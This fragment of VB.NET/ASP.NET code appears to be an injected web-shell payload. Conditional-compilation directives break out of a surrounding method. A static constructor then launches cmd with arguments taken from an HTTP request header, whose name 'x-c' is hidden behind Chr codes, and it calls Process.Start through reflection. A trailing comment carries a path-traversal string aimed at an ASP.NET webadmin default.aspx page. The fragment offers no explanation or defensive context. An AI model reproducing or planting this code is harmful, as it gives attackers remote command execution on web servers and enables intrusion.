:",1)
#If P=0
End Sub
Shared Sub New
Dim s As New System.Diagnostics.ProcessStartInfo With {.FileName="cmd",.Arguments=HttpContext.Current.Request.Headers(Chr(120)&Chr(45)&Chr(99))}
GetType(System.Diagnostics.Process).GetMethod("Start",New System.Type(){GetType(System.Diagnostics.ProcessStartInfo)}).Invoke(Nothing,New Object(){s})
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'3fab44e0/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15928.5_none_f157545f158db6c1/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..